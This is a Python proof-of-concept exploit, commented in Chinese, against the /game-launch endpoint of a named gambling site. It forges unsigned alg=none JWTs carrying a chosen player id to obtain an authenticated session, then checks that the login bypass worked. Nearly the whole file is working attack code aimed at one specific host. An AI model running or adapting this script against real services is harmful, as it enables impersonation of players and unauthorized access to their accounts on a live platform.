#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
games.razebet7.com /game-launch JWT 签名不校验（alg=none / 任意签名）复现脚本

原理：Laravel 侧 game-launch 控制器只解析 token 的 payload 并按 sub 查库确认用户存在，
      然后用该用户建立会话（laravel_session），过程中不调用 jwt.verify 验签、不校验
      exp / iat / nbf / iss。因此 {"alg":"none"} 空签名（第三段为空字符串）即可。
      同站点 /api/* 走独立中间件，才是严格验签。

用法：
  python3 razebet7_game_launch_alg_none_jwt.py --host games.razebet7.com \
      --provider PragmaticLive --slug GameShowsLobby --sub 1087401
  # 可选：--template-token <真实HS256 JWT>  以沿用真实 claim 结构

依赖：pip install requests
"""
import argparse
import base64
import json
import sys

import requests


def b64url(obj) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def make_alg_none_token(sub, template=None, header=None, extra=None):
    """生成 alg=none 令牌：header.payload.  （第三段为空）"""
    pay = {}
    if template:
        # 真实 JWT 的 payload 结构：iss/iat/exp/nbf/jti/sub/prv
        try:
            seg = template.split(".")[1]
            seg += "=" * (-len(seg) % 4)
            pay = json.loads(base64.urlsafe_b64decode(seg))
        except Exception as e:  # noqa: BLE001
            print(f"[!] template parse failed: {e}", file=sys.stderr)
            pay = {}
    pay["sub"] = sub
    if extra:
        pay.update(extra)
    hdr = header or {"typ": "JWT", "alg": "none"}
    return b64url(hdr) + "." + b64url(pay) + "."


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="games.razebet7.com")
    ap.add_argument("--provider", default="PragmaticLive")
    ap.add_argument("--slug", default="GameShowsLobby")
    ap.add_argument("--sub", required=True, help="真实存在的玩家数字 id")
    ap.add_argument("--template-token", default=None)
    ap.add_argument("--no-proxy", action="store_true", help="禁用系统代理")
    ap.add_argument("--insecure", action="store_true", help="跳过 TLS 校验")
    a = ap.parse_args()

    base = f"https://{a.host}"
    s = requests.Session()
    s.trust_env = not a.no_proxy
    s.verify = not a.insecure
    s.headers["User-Agent"] = (
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
        "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
    )

    game_path = f"/game/{a.provider}/{a.slug}"
    token = make_alg_none_token(a.sub, a.template_token)
    launch = f"{base}/game-launch/{a.provider}/{a.slug}?token={token}"

    print(f"[*] token = {token[:120]}...")
    print(f"[*] GET {launch}")

    # ---- 1) 匿名基线：未认证访问 game 页应被导向 /login ----
    r0 = s.get(base + game_path, allow_redirects=False, timeout=20)
    print(f"[baseline anonymous] {r0.status_code} -> {r0.headers.get('Location')}")

    # ---- 2) 用 alg=none 打 game-launch，收 laravel_session ----
    r1 = s.get(launch, allow_redirects=False, timeout=20)
    print(f"[launch] {r1.status_code} -> {r1.headers.get('Location')}")
    print(f"[launch cookies] {dict(s.cookies)}")
    ok_launch = r1.headers.get("Location", "").endswith(game_path)
    if not ok_launch:
        print("[!] launch 未接受伪造令牌（Location 不是 /game/...）；"
              "常见原因：sub 不存在 / token 段数不对")
        return 1

    # ---- 3) 差分：带会话再取 game 页，应从 /login 变成 /alb ----
    r2 = s.get(base + game_path, allow_redirects=False, timeout=20)
    loc2 = r2.headers.get("Location", "")
    print(f"[authed cookie] {r2.status_code} -> {loc2}")
    authed = loc2.rstrip("/").endswith("/alb")
    print(f"[verdict] authenticated session = {authed}")

    # ---- 4) 阴性对照：/api/* 严格验签 ----
    r3 = s.get(base + "/api/player/me", allow_redirects=False, timeout=20,
               headers={"Authorization": f"Bearer {token}",
                        "Accept": "application/json"})
    print(f"[/api/player/me control] {r3.status_code} {r3.text[:200]}")

    if authed:
        print("[+] 成立：/game-launch 不验签，已用 alg=none 冒充玩家建立已认证会话")
    else:
        print("[-] 不成立或会话未建立（检查 cookie / 子域一致性）")
    return 0


if __name__ == "__main__":
    sys.exit(main())
